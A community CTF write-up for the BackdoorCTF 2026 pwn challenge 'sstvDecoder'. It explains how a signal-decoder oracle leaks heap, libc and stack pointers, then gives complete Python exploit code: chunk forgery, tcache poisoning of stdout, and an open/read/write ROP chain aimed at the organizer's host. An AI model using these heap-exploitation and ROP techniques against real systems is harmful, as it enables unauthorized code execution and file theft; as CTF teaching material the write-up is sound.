# Writeup — sstvDecoder (Pwn, 468 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Pwn / sstvDecoder — 468 pts, 129 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `nc 127.0.0.1 6023` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Pwn/sstvDecoder/recreate/server" && socat -T600 TCP-LISTEN:6023,reuseaddr,fork EXEC:"env LD_LIBRARY_PATH=./lib ./challenge"`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

The decoder accepts WAV-like signals but prints almost nothing. There is no convenient pointer leak in its normal output.

## Solution

`vis` provides the leak: the decoder’s Goertzel tests convert samples near a live pointer into one-bit inequalities. Forging a chunk size in notes and reusing it for another WAV moves the live record’s WAV pointer one byte while preserving its unknown high bytes. Chosen samples recover a heap pointer. A forged unsorted-bin chunk yields a libc pointer, and further probes recover the libc base.

The first live ROP failed because libcrypto did not sit at the local test offset from libc. The final exploit leaks `SHA256_Update@GOT` too, computes the actual libcrypto base, leaks `environ` and the saved return site, then builds an open/read/write chain. The remote output contained exactly one flag candidate, which the platform accepted.

The exploit below includes the signal constructors it imports. No debugger or `/proc` read is used in the live path.

**Process**

1. The notes field uses unbounded `%s` after the WAV allocation. Heap grooming lets it overwrite a neighboring live record. A forged chunk size, followed by an exact-length WAV upload, changes only the low byte of that record's WAV pointer without zeroing its unknown high bytes.
2. Put the shifted pointer into a Robot36 VIS sample window. `vis` exposes seven Goertzel frequency decisions; one depends on pointer bytes. Re-uploading chosen notes next to the same pointer changes the inequality boundary. Repeated boundary searches recover the heap pointer.
3. Forge a large interior chunk and free it into the unsorted bin. Its forward pointer contains a libc address. Repeat the chosen-sample VIS measurement to recover that pointer and subtract the bundled libc offset.
4. Poison the tcache to write to `stdout`. Use a bounded output leak to read `environ`, then locate the saved `do_upload` return address on the stack. The organizer's libcrypto mapping differed from local tests, so leak `SHA256_Update@GOT` and calculate libcrypto's base instead of assuming a fixed offset.
5. Overwrite the saved return path with an `openat`/`read`/`write` chain allowed by the seccomp filter. A local marker confirmed ROP execution; the final remote run printed exactly one flag candidate.

Measures the decoder's VIS response to chosen samples while preserving the target pointer.

```python
"""Exercise the VIS oracle with chosen slot-2 notes while preserving its pointer."""
import math, os, random, re, select, struct, subprocess

Q=lambda n: struct.pack('<Q',n)
rate=210
samples=[0]*177
samples[:2]=[16000,-16000]
for bit in range(6):
    for i in range(6): samples[134+bit*6+i]=round(16000*math.sin(2*math.pi*1300*i/rate))
raw=struct.pack('<177h',*samples)
fmt=struct.pack('<HHIIHH',1,1,rate,rate*2,2,16)
wav=b'RIFF'+struct.pack('<I',36+len(raw))+b'WAVEfmt '+struct.pack('<I',16)+fmt+b'data'+struct.pack('<I',len(raw))+raw
victim=bytearray(b'X'*0x190); victim[0x40:]=wav[:0x150]
class S:
    def __init__(self):
        self.p=subprocess.Popen(['/challenge/challenge'],env={'LD_LIBRARY_PATH':'/challenge/lib'},stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.STDOUT,bufsize=0)
        self.buf=bytearray()
    def until(self,x):
        while x not in self.buf:
            if not select.select([self.p.stdout],[],[],2)[0]: raise TimeoutError(bytes(self.buf))
            y=os.read(self.p.stdout.fileno(),4096)
            if not y: raise EOFError(bytes(self.buf))
            self.buf.extend(y)
        i=self.buf.index(x)+len(x); y=bytes(self.buf[:i]);del self.buf[:i];return y
    def send(self,x,y): self.until(x);self.p.stdin.write(y);self.p.stdin.flush()
    def upload(self,w,n=b'A',filename=b'a'):
        self.send(b'> ',b'1\n');self.send(b'file name: ',filename+b'\n')
        self.send(b'Enter size of wav file: ',str(len(w)).encode()+b'\n')
        self.send(b'Enter wav file data: ',w);self.send(b'notes: ',n+b'\n')
        return self.until(b'uploaded into slot ')+self.until(b'\n')
    def unload(self,i): self.send(b'> ',b'3\n');self.send(b'slot index: ',str(i).encode()+b'\n');return self.until(b'released')
    def convert(self,i):
        self.send(b'> ',b'2\n');self.send(b'slot index: ',str(i).encode()+b'\n')
        return self.until(b'=== sstv ingest ===').splitlines()[0]
    def ptr(self,slot):
        maps=open(f'/proc/{self.p.pid}/maps').read()
        base=int(re.search(r'^([0-9a-f]+)-[0-9a-f]+ .* /challenge/challenge$',maps,re.M).group(1),16)
        with open(f'/proc/{self.p.pid}/mem','rb',buffering=0) as mem:
            mem.seek(base+0x6100+8*slot);rec=struct.unpack('<Q',mem.read(8))[0]
            mem.seek(rec+0x20);return struct.unpack('<Q',mem.read(8))[0]
    def close(self): self.p.kill();self.p.wait()

def mag(v,f):
    n=len(v); theta=2*math.pi*(0.5+n*f/rate)/n
    c=2*math.cos(theta); p1=p2=0.
    for x in v: p1,p2=x+c*p1-p2,p1
    return math.hypot(p1-math.cos(theta)*p2,math.sin(theta)*p2)
def predict(ptr,n):
    v=struct.unpack('<6h',Q(ptr)+n)
    return int(mag(v,1100)>mag(v,1300))

def setup():
    s=S()
    notes=bytearray(b'A'*0x28);notes[0x20:0x28]=Q(0x81)
    s.upload(b'R'*72,bytes(notes));s.upload(bytes(victim));s.upload(b'T'*72,b'Z')
    s.unload(0)
    data=bytearray(b'B'*0x71);data[0x48:0x50]=Q(0x51);data[-1]=0xd0
    s.upload(bytes(data))
    return s

if __name__=='__main__':
 s=setup()
 try:
    ptr=s.ptr(2)
    print('pointer',hex(ptr),flush=True)
    for j in range(25):
        n=os.urandom(4)
        if any(x in (9,10,11,12,13,32) for x in n): continue
        s.unload(2);s.upload(b'T'*72,n)
        out=s.convert(1)
        actual=bool(re.search(rb'vis=(\d+)',out) and (int(re.search(rb'vis=(\d+)',out).group(1))&64))
        print(j,n.hex(),hex(s.ptr(2)),predict(ptr,n),int(actual),out,flush=True)
 finally:s.close()
```

Tests whether a forged interior chunk can enter the unsorted bin in the local service.

```python
"""Local-only test: free a forged interior chunk into the unsorted bin."""
import os, re, struct
from multibit_probe import setup, Q, wav

def setup_unsorted():
    s=setup()
    heap=s.ptr(2)-0x580
    s.unload(2)
    large=bytearray(b'L'*0x800)
    large[0x3d0:0x3d8]=Q(0x430)
    large[0x3d8:0x3e0]=Q(0x51)
    large[0x428:0x430]=Q(0x51)
    notes=bytearray(b'A'*0x28);notes[0x20:0x28]=Q(0x431)
    s.upload(bytes(large),bytes(notes))
    # Recreate slot 0's 0x80 chunk with a forged 0x270 size.
    s.unload(0)
    notes0=bytearray(b'A'*0x28);notes0[0x20:0x28]=Q(0x271)
    s.upload(b'R'*0x71,bytes(notes0))
    s.unload(0)
    buf=bytearray(b'B'*0x268)
    def put(addr,data):buf[addr-0x2f0:addr-0x2f0+len(data)]=data
    put(0x338,Q(0x51))
    put(0x340,b'a\0')
    put(0x360,Q(heap+0x400))
    put(0x388,Q(0x1a1))
    # RIFF header at heap+0x400; its VIS bit 6 reads heap+0x580.
    put(0x400,wav[:0x130])
    put(0x528,Q(0x51))
    put(0x530,b'a\0')
    put(0x550,Q(heap+0x580))
    s.upload(bytes(buf))
    assert s.ptr(1)==heap+0x400 and s.ptr(2)==heap+0x580
    s.unload(2)
    maps=open(f'/proc/{s.p.pid}/maps').read()
    with open(f'/proc/{s.p.pid}/mem','rb',buffering=0) as mem:
        mem.seek(heap+0x570);data=mem.read(0x30)
    fd=struct.unpack('<Q',data[0x10:0x18])[0]
    libc_base=int(re.search(r'^([0-9a-f]+)-[0-9a-f]+ .* /challenge/lib/libc.so.6$',maps,re.M).group(1),16)
    assert fd-libc_base==0x204b20
    return s,heap,fd,libc_base

if __name__=='__main__':
    s,heap,fd,libc_base=setup_unsorted()
    try:
        print('heap',hex(heap),'fd',hex(fd),'libc base',hex(libc_base),flush=True)
        print('oracle',s.convert(1),flush=True)
    finally:s.close()
```

Checks whether chosen samples turn the VIS decoder into a repeatable libc pointer oracle.

```python
"""Local test of a repeatable chosen-sample libc pointer VIS oracle."""
import math, os, re, struct
from multibit_probe import Q, wav
from unsorted_probe import setup_unsorted

def mag(v,rate,f):
    n=len(v);th=2*math.pi*(.5+n*f/rate)/n;c=2*math.cos(th);p1=p2=0.
    for x in v:p1,p2=(x+c*p1-p2,p1)
    return math.hypot(p1-math.cos(th)*p2,math.sin(th)*p2)
def header(rate,delta,bit=6):
    N=int(.03*rate)
    start=2*int(.3*rate)+int(.01*rate)+(1+bit)*N
    return 0x580+delta-44-2*start
def payload(heap,rate,delta,prev):
    hdr=header(rate,delta)
    buf=bytearray(b'B'*0x290)
    def put(addr,data):buf[addr-0x2f0:addr-0x2f0+len(data)]=data
    put(0x338,Q(0x51));put(0x340,b'a\0');put(0x360,Q(heap+0x400));put(0x388,Q(0x1a1))
    w=bytearray(wav);w[4:8]=struct.pack('<I',0x1000);w[24:28]=struct.pack('<I',rate);w[28:32]=struct.pack('<I',rate*2);w[40:44]=struct.pack('<I',0x1000)
    w[46:48]=struct.pack('<h',16000)
    put(hdr,w[:max(0,min(len(w),0x580-hdr))])
    put(0x528,Q(0x51));put(0x530,b'a\0');put(0x550,Q(heap+hdr))
    put(0x570,prev);put(0x578,Q(0x431))
    return bytes(buf)

def setup_chosen():
    s,heap,fd,libc=setup_unsorted()
    s.upload(b'L'*0x500,b'Z')
    assert s.ptr(2)-heap==0xde0, hex(s.ptr(2)-heap)
    s.unload(0)
    notes0=bytearray(b'A'*0x28);notes0[0x20:0x28]=Q(0x2a1)
    initial=payload(heap,280,-12,b'A'*8)
    s.upload(initial[:0x268],bytes(notes0))
    return s,heap,libc+0x204f10

if __name__=='__main__':
 s,heap,ptr=setup_chosen()
 try:
    for i in range(20):
        s.unload(0)
        prev=os.urandom(8)
        rate=280
        delta=(-12,-10)[i%2]
        s.upload(payload(heap,rate,delta,prev))
        out=s.convert(2)
        m=re.search(rb'vis=(-?\d+)',out)
        bit=None if not m or int(m.group(1))<0 else bool(int(m.group(1))&64)
        with open(f'/proc/{s.p.pid}/mem','rb',buffering=0) as mem:
            mem.seek(heap+0x580+delta);v=struct.unpack('<8h',mem.read(16))
        expected=mag(v,rate,1100)>mag(v,rate,1300)
        print(i,delta,prev.hex(),bit,expected,v,out,flush=True)
 finally:s.close()
```

Combines the pointer leak, heap manipulation, and final write into the working SSTV exploit.

```python
"""SSTV decoder exploit. Local mode runs through sandbox_run; live uses organizer TCP."""
import bisect, math, os, re, select, socket, struct, sys, time
import numpy as np
from scipy.optimize import least_squares
from multibit_probe import S,Q,wav,victim
from libc_chosen_probe import payload

class Remote(S):
    def __init__(self):
        self.sock=socket.create_connection(('136.71.32.116',6023),timeout=8)
        self.sock.settimeout(8)
        self.buf=bytearray()
    def until(self,x):
        while x not in self.buf:
            y=self.sock.recv(4096)
            if not y:raise EOFError(bytes(self.buf))
            self.buf.extend(y)
        i=self.buf.index(x)+len(x);y=bytes(self.buf[:i]);del self.buf[:i];return y
    def send(self,x,y):self.until(x);self.sock.sendall(y)
    def close(self):self.sock.close()

def parse_vis(out):
    m=re.search(rb'vis=(-?\d+)',out)
    if m and int(m.group(1))>=0:return int(m.group(1))
    if b'decoded successfully' in out:return 8
    raise RuntimeError(('unexpected conversion',out[:120]))
def matrix(rate,n):
    mats=[]
    for f in (1100,1300):
        th=2*math.pi*(.5+n*f/rate)/n;c=2*math.cos(th);z=[]
        for j in range(n):
            p1=p2=0.
            for i in range(n):p1,p2=(int(i==j)+c*p1-p2,p1)
            z.append(complex(p1-math.cos(th)*p2,math.sin(th)*p2))
        z=np.array(z);mats.append(np.real(z[:,None]*np.conj(z[None,:])))
    return mats[0]-mats[1]

def setup_heap(s):
    notes=bytearray(b'A'*0x28);notes[0x20:0x28]=Q(0x81)
    s.upload(b'R'*72,bytes(notes));s.upload(bytes(victim));s.upload(b'T'*72,b'Z')
    s.unload(0)
    data=bytearray(b'B'*0x71);data[0x48:0x50]=Q(0x51);data[-1]=0xd0
    s.upload(bytes(data))

def recover_heap(s):
    allowed=[i for i in range(-32768,32768) if all(b not in (9,10,11,12,13,32) for b in struct.pack('<h',i))]
    q=matrix(210,6)
    obs=[];boundaries=[]
    def ask(x,y):
        s.unload(2);s.upload(b'T'*72,struct.pack('<hh',x,y))
        bit=bool(parse_vis(s.convert(1))&64)
        obs.append((x,y,bit));return bit
    def boundary(fixed,axis):
        lo,hi=0,len(allowed)-1
        def pair(i):return (fixed,allowed[i]) if axis==1 else (allowed[i],fixed)
        a=ask(*pair(lo));b=ask(*pair(hi))
        if a==b:return None
        while hi-lo>1:
            mid=(lo+hi)//2
            if ask(*pair(mid))==a:lo=mid
            else:hi=mid
        if allowed[hi]-allowed[lo]>4:return None
        return (fixed,(allowed[lo]+allowed[hi])/2) if axis==1 else ((allowed[lo]+allowed[hi])/2,fixed)
    for axis in (1,0):
        for target in list(range(-30000,30001,10000))+list(range(-32000,32001,2000)):
            j=bisect.bisect_left(allowed,target)
            fixed=min((allowed[k] for k in (j-1,j) if 0<=k<len(allowed)),key=lambda v:abs(v-target))
            p=boundary(fixed,axis)
            if p is not None:boundaries.append(p)
            if len(boundaries)>=7:break
        if len(boundaries)>=7:break
    if len(boundaries)<3:raise RuntimeError('too few heap boundaries')
    A=np.array([[2*x,2*y,1] for x,y in boundaries]);rhs=np.array([-2*q[4,5]*x*y for x,y in boundaries])
    bx,by,_=np.linalg.lstsq(A,rhs,rcond=None)[0]
    fits=[]
    for nib in range(16):
        s0=nib*4096+0x580
        if s0>=32768:s0-=65536
        guess=np.linalg.solve(q[4:6,1:3],np.array([bx,by])-q[4:6,0]*s0)
        def residual(w):
            u=np.array([s0,w[0],w[1],0.]);out=[]
            for x,y in boundaries:
                z=np.r_[u,x,y];deriv=abs(2*q[5,:]@z)+abs(2*q[4,:]@z)+1000
                out.append((z@q@z)/deriv)
            return out
        starts=[np.clip(guess,[-32767,0x5001],[32766,0x6fff]),np.array([0.,0x6000]),np.array([-20000.,0x5800]),np.array([20000.,0x6800])]
        fit=min((least_squares(residual,v,bounds=([-32768,0x5000],[32767,0x7000]),max_nfev=300) for v in starts),key=lambda z:np.linalg.norm(z.fun))
        fits.append((np.linalg.norm(fit.fun),s0,*fit.x))
    fits.sort()
    candidates=[]
    for err,s0,s1,s2 in fits:
        if err>5:continue
        for a in range(max(-32768,round(s1)-80),min(32767,round(s1)+80)+1):
            for b in range(max(0x5000,round(s2)-80),min(0x7000,round(s2)+80)+1):
                u=np.array([s0,a,b,0.])
                if all(bool(np.r_[u,x,y]@q@np.r_[u,x,y]>0)==bit for x,y,bit in obs):candidates.append((s0,a,b))
    candidates=list(set(candidates))
    if not candidates:raise RuntimeError('heap address has no candidates')
    def sign(c,x,y):
        z=np.array([*c,0.,x,y]);return bool(z@q@z>0)
    for _ in range(30):
        if len(candidates)==1:break
        choice=None
        for x in allowed[::4]:
            c=candidates[0];u=np.array([*c,0.]);a=2*(q[4,5]*x+q[5,:4]@u)
            if abs(a)<1e-9:continue
            y=-(u@q[:4,:4]@u+2*(q[4,:4]@u)*x)/a
            j=bisect.bisect_left(allowed,y)
            for k in (j-2,j-1,j,j+1):
                if 0<=k<len(allowed):
                    yy=allowed[k]
                    if len({sign(c,x,yy) for c in candidates})>1:choice=(x,yy);break
            if choice:break
        if not choice:break
        bit=ask(*choice);candidates=[c for c in candidates if sign(c,*choice)==bit]
    if len(candidates)!=1:raise RuntimeError(('heap address ambiguous',len(candidates)))
    s0,s1,s2=candidates[0]
    ptr=(s2<<32)|((s1&0xffff)<<16)|(s0&0xffff)
    return ptr-0x580

def setup_libc(s,heap):
    s.unload(2)
    large=bytearray(b'L'*0x800)
    large[0x3d0:0x3d8]=Q(0x430);large[0x3d8:0x3e0]=Q(0x51);large[0x428:0x430]=Q(0x51)
    notes=bytearray(b'A'*0x28);notes[0x20:0x28]=Q(0x431)
    s.upload(bytes(large),bytes(notes))
    s.unload(0)
    notes0=bytearray(b'A'*0x28);notes0[0x20:0x28]=Q(0x271)
    s.upload(b'R'*0x71,bytes(notes0));s.unload(0)
    b=bytearray(b'B'*0x268)
    def put(addr,data):b[addr-0x2f0:addr-0x2f0+len(data)]=data
    put(0x338,Q(0x51));put(0x340,b'a\0');put(0x360,Q(heap+0x400));put(0x388,Q(0x1a1))
    put(0x400,wav[:0x130]);put(0x528,Q(0x51));put(0x530,b'a\0');put(0x550,Q(heap+0x580))
    s.upload(bytes(b));s.unload(2)
    s.upload(b'L'*0x500,b'Z')
    s.unload(0)
    notes0=bytearray(b'A'*0x28);notes0[0x20:0x28]=Q(0x2a1)
    s.upload(payload(heap,280,-12,b'A'*8)[:0x268],bytes(notes0))

def recover_libc(s,heap):
    q=matrix(280,8);obs=[]
    def ask(rate,delta,prev):
        s.unload(0);s.upload(payload(heap,rate,delta,prev))
        bit=bool(parse_vis(s.convert(2))&64)
        obs.append((rate,delta,prev,bit));return bit
    def low(x,y):return ask(280,-12,b'A'*4+struct.pack('<hh',x,y))
    boundaries=[]
    for x in (-30000,-20000,-10000,0,10000,20000,30000):
        lo,hi=-32768,32767;a=low(x,lo);b=low(x,hi)
        if a==b:continue
        while hi-lo>1:
            mid=(lo+hi)//2
            if low(x,mid)==a:lo=mid
            else:hi=mid
        boundaries.append((x,(lo+hi)/2))
    if len(boundaries)<3:raise RuntimeError('too few libc boundaries')
    A=np.array([[2*x,2*y,1] for x,y in boundaries]);rhs=np.array([-2*q[0,1]*x*y for x,y in boundaries])
    bx,by,_=np.linalg.lstsq(A,rhs,rcond=None)[0]
    est=np.linalg.solve(q[np.ix_([0,1],[6,7])],np.array([bx-q[0,2]*1073,by-q[1,2]*1073]))
    def low_model(s0,s1,x,y):
        v=np.array([x,y,1073,0,0,0,s0,s1],dtype=float);return bool(v@q@v>0)
    candidates=[]
    for nib in range(16):
        s0=nib*4096+0xf10
        if s0>=32768:s0-=65536
        if abs(s0-est[0])>1500:continue
        for s1 in range(max(-32768,round(est[1])-1000),min(32767,round(est[1])+1000)+1):
            if all(low_model(s0,s1,*struct.unpack('<hh',prev[4:8]))==bit for _,delta,prev,bit in obs if delta==-12):candidates.append((s0,s1))
    if not candidates:raise RuntimeError('no libc low address')
    for _ in range(30):
        if len(candidates)==1:break
        choice=None
        for x in range(-32768,32768,32):
            s0,s1=candidates[0];v=np.array([x,0,1073,0,0,0,s0,s1],dtype=float);a=2*q[1,:]@v
            if abs(a)<1:continue
            y=-v@q@v/a
            for yy in (round(y)-1,round(y),round(y)+1):
                if -32768<=yy<=32767 and len({low_model(a,b,x,yy) for a,b in candidates})>1:choice=(x,yy);break
            if choice:break
        if not choice:break
        bit=low(*choice);candidates=[c for c in candidates if low_model(*c,*choice)==bit]
    if len(candidates)!=1:raise RuntimeError(('libc low address ambiguous',len(candidates)))
    s0,s1=candidates[0]
    qm={r:matrix(r,8) for r in range(272,293)}
    def high_model(h,x,y,rate):
        v=np.array([x,y,h,0,s0,s1,h,0],dtype=float);return bool(v@qm[rate]@v>0)
    def high_ask(x,y,rate):
        s.unload(0);s.upload(payload(heap,rate,0,b'A'*8)+struct.pack('<hh',x,y))
        return bool(parse_vis(s.convert(2))&64)
    high=list(range(0x7000,0x8000))
    for _ in range(30):
        if len(high)==1:break
        mid=high[len(high)//2];choice=None;quality=0
        for rate,qrate in qm.items():
            for x in range(-32000,32001,1000):
                v0=np.array([x,0,mid,0,s0,s1,mid,0],dtype=float);a=2*qrate[1,:]@v0
                if abs(a)<1:continue
                y=-v0@qrate@v0/a
                for yy in (round(y)-1,round(y),round(y)+1):
                    if not -32768<=yy<=32767:continue
                    v=np.zeros((len(high),8));v[:,0]=x;v[:,1]=yy;v[:,2]=high;v[:,4]=s0;v[:,5]=s1;v[:,6]=high
                    pred=np.einsum('bi,ij,bj->b',v,qrate,v)>0
                    split=min(int(pred.sum()),len(high)-int(pred.sum()))
                    if split>quality:choice=(x,yy,rate);quality=split
        if not choice:break
        x,y,rate=choice;bit=high_ask(x,y,rate);high=[h for h in high if high_model(h,x,y,rate)==bit]
    if len(high)!=1:raise RuntimeError(('libc high address ambiguous',len(high)))
    ptr=(high[0]<<32)|((s1&0xffff)<<16)|(s0&0xffff)
    libc=ptr-0x204f10
    if libc&0xfff:raise RuntimeError('libc address not page aligned')
    # The high-word oracle changes FD's lower four bytes. Put the original
    # large-bin link back before a later allocation scans that bin.
    s.unload(0);s.upload(payload(heap,280,0,b'A'*8)+Q(ptr)[:4])
    return libc

def allowed_bytes(b):return all(x not in (9,10,11,12,13,32) for x in b)
def packet_upload(w,notes=b'a',name=b'a'):
    return b'1\n'+name+b'\n'+str(len(w)).encode()+b'\n'+w+notes+b'\n'
def packet_unload(i):return b'3\n'+str(i).encode()+b'\n'
def bufwrite(heap,stdout):
    b=bytearray(b'B'*0x290)
    def put(addr,data):b[addr-0x2f0:addr-0x2f0+len(data)]=data
    put(0x338,Q(0x51));put(0x360,Q(stdout));put(0x388,Q(0x1a1));put(0x528,Q(0x51));put(0x550,Q(heap+0xde0))
    return bytes(b)
def rop_payload(libc,crypto,target,paths):
    poprdi=libc+0x10c08d;poprsi=libc+0x110b7d;poprdx=crypto+0xe7292;ret=poprdi+1
    chain=[0,ret];out=bytearray(0x2a0);pos=0x240;pathptr=[]
    for p in paths:
        if pos+len(p)+1>0x290:raise ValueError('paths do not fit')
        out[pos:pos+len(p)+1]=p+b'\0';pathptr.append(target+pos);pos+=len(p)+1
    marker=b'ROP_STAGE_OK\n';out[0x290:0x290+len(marker)]=marker
    chain += [poprdi,3]
    if len(chain)%2:chain.append(ret)
    chain.append(libc+0x1169b0) # close(3) makes 3 the first free file descriptor
    chain += [poprdi,1,poprsi,target+0x290,poprdx,len(marker)]
    if len(chain)%2:chain.append(ret)
    chain.append(libc+0x11c830)
    for p in pathptr:
        chain += [poprdi,p,poprsi,0]
        if len(chain)%2:chain.append(ret)
        chain.append(libc+0x11b3f0)
    buf=target+0x2b0
    for fn,args in ((libc+0x11bd20,[(poprdi,3),(poprsi,buf),(poprdx,0x100)]),
                    (libc+0x11c830,[(poprdi,1),(poprsi,buf),(poprdx,0x100)])):
        for gadget,value in args:chain += [gadget,value]
        if len(chain)%2:chain.append(ret)
        chain.append(fn)
    if len(chain)*8>0x240:raise ValueError('ROP chain too long')
    for i,v in enumerate(chain):out[i*8:i*8+8]=Q(v)
    return bytes(out)

def send_raw(s,b):
    if isinstance(s,Remote):s.sock.sendall(b)
    else:s.p.stdin.write(b);s.p.stdin.flush()
def recv_some(s,timeout):
    if isinstance(s,Remote):
        s.sock.settimeout(timeout)
        try:return s.sock.recv(4096)
        except socket.timeout:return b''
    if select.select([s.p.stdout],[],[],timeout)[0]:return os.read(s.p.stdout.fileno(),4096)
    return b''
def take_exact(s,n):
    while len(s.buf)<n:
        chunk=recv_some(s,8)
        if not chunk:raise EOFError(('short binary leak',len(s.buf),n))
        s.buf.extend(chunk)
    out=bytes(s.buf[:n]);del s.buf[:n]
    return out
def notes_size(size):
    n=bytearray(b'A'*0x28);n[0x20:0x28]=Q(size);return bytes(n)
def poison_name(heap,size,target):
    encoded=target^((heap+0x2f0)>>12)
    if not allowed_bytes(Q(encoded)):raise RuntimeError('encoded pointer has whitespace')
    return b'a\0'+b'A'*(0x48-2)+Q(size)+Q(encoded)
def leakfile(libc,base,length):
    stdout=libc+0x2055c0;shortbuf=stdout+0x83
    vals=[0xfbad1800,0,0,0,base,base+length,base+length,shortbuf,shortbuf+1,0,0,0,0,libc+0x2048e0]
    return b''.join(Q(v) for v in vals)+b'\x01'
def do_stdout_leak(s,libc,base,length,slot):
    data=leakfile(libc,base,length)
    s.send(b'> ',b'1\n');s.send(b'file name: ',b'a\n');s.send(b'Enter size of wav file: ',b'113\n')
    s.send(b'Enter wav file data: ',data)
    raw=take_exact(s,length)
    s.until(b'SHA-256: ');s.until(b'\n')
    s.send(b'notes: ',b'a\n')
    s.until(f'uploaded into slot {slot}\n'.encode())
    return raw

def exploit(s,local=False):
    setup_heap(s);heap=recover_heap(s)
    print('heap base',hex(heap),flush=True)
    setup_libc(s,heap);libc=recover_libc(s,heap)
    print('libc base',hex(libc),flush=True)
    b=bytearray(payload(heap,280,0,b'A'*8));b[0x360-0x2f0:0x368-0x2f0]=Q(heap+0x390)
    s.unload(0);s.upload(bytes(b));s.unload(1)
    s.upload(b'G'*0x71);s.unload(1)
    s.unload(0)
    n=bytearray(b'A'*0x28);n[0x20:0x28]=Q(0x81)
    s.upload(payload(heap,280,0,b'A'*8),bytes(n));s.unload(0)
    stdout=libc+0x2055c0
    s.upload(b'R'*0x71,filename=poison_name(heap,0x81,stdout))
    stack=int.from_bytes(do_stdout_leak(s,libc,libc+0x20bd58,8,1),'little')
    if not 0x7f0000000000<=stack<0x800000000000:raise RuntimeError(('invalid stack leak',hex(stack)))
    print('environ stack pointer',hex(stack),flush=True)
    # Restore slot 2's real large WAV pointer, release it, then seed and
    # poison another 0x80 tcache pair for a bounded stack-memory leak.
    s.unload(0);s.upload(b'R'*0x71,notes_size(0x2a1));s.unload(0)
    s.upload(bufwrite(heap,stdout));s.unload(2)
    s.upload(b'G'*0x71);s.unload(2)
    s.unload(0);s.upload(bufwrite(heap,stdout),notes_size(0x81));s.unload(0)
    s.upload(b'R'*0x71,filename=poison_name(heap,0x81,stdout))
    leak_start=stack-0xa00;raw=do_stdout_leak(s,libc,leak_start,0x900,2)
    frames=[]
    for off in range(8,len(raw)-7,8):
        val=struct.unpack('<Q',raw[off:off+8])[0]
        prior=struct.unpack('<Q',raw[off-8:off])[0]
        addr=leak_start+off
        if (val&0xfff)==0x84 and 0x550000000000<=val<0x700000000000 and prior==addr+0x18:
            frames.append((addr-8,val-0x3084))
    if len(frames)!=1:raise RuntimeError(('saved return frame ambiguous',len(frames)))
    target,pie=frames[0]
    print('observed return frame',hex(target),'PIE base',hex(pie),flush=True)
    # The orphaned small chunk still contains its old tcache key. Enlarge
    # the writer once and clear that key before freeing it to open slot 2.
    s.unload(0);s.upload(b'R'*0x71,notes_size(0x2b1));s.unload(0)
    w=bytearray(bufwrite(heap,stdout)+b'\0'*0x10)
    w[0x550-0x2f0:0x558-0x2f0]=Q(heap+0x580)
    w[0x578-0x2f0:0x580-0x2f0]=Q(0x81)
    s.upload(bytes(w));s.unload(2)
    # Resolve the libcrypto mapping through a GOT entry. Its distance from
    # libc is stable locally but can differ on the organizer's loader.
    s.upload(b'G'*0x71);s.unload(2)
    s.unload(0);s.upload(bytes(w),notes_size(0x81));s.unload(0)
    s.upload(b'R'*0x71,filename=poison_name(heap,0x81,stdout))
    sha_update=int.from_bytes(do_stdout_leak(s,libc,pie+0x60a8,8,2),'little')
    crypto=sha_update-0x33d410
    if crypto&0xfff or not 0x700000000000<=crypto<0x800000000000:
        raise RuntimeError(('invalid libcrypto base',hex(crypto)))
    print('libcrypto base',hex(crypto),flush=True)
    s.unload(0);s.upload(b'R'*0x71,notes_size(0x2b1));s.unload(0)
    s.upload(bytes(w));s.unload(2)
    s.upload(b'G'*0x2a0);s.unload(2);s.unload(0)
    name2=poison_name(heap,0x2b1,target)
    w=bytes(w)
    paths=[b'/flag',b'/flag.txt',b'flag',b'flag.txt',b'/app/flag',b'/challenge/flag']
    paths.append(b'/challenge/testdata' if local else b'/home/ctf/flag')
    chain=rop_payload(libc,crypto,target,paths)
    s.upload(w,filename=name2)
    s.upload(chain)
    output=bytearray(s.buf);s.buf.clear();deadline=time.monotonic()+12
    while time.monotonic()<deadline:
        chunk=recv_some(s,.5)
        if not chunk:continue
        output.extend(chunk)
        if (b'ORW_LOCAL_OK_8c4f' if local else b'flag{') in output:break
    if local:
        print('local ORW success',b'ORW_LOCAL_OK_8c4f' in output,'ROP marker',b'ROP_STAGE_OK' in output,flush=True)
    else:
        matches=re.findall(rb'flag\{[^}\r\n]{1,200}\}',output)
        print('ROP marker',b'ROP_STAGE_OK' in output,'output bytes',len(output),'flag candidates from ORW',len(matches),flush=True)
        if matches:return matches[0].decode('ascii')
    return None

if __name__=='__main__':
    local='--local' in sys.argv
    s=S() if local else Remote()
    try:
        flag=exploit(s,local)
        if flag:print('RECOVERED_FLAG',flag,flush=True)
    finally:s.close()
```

**Flag:** `flag{th3y_s41d_n0_l34k_th3y_w3r3_br0k3_4nd_wr0ng_a4l13d}`
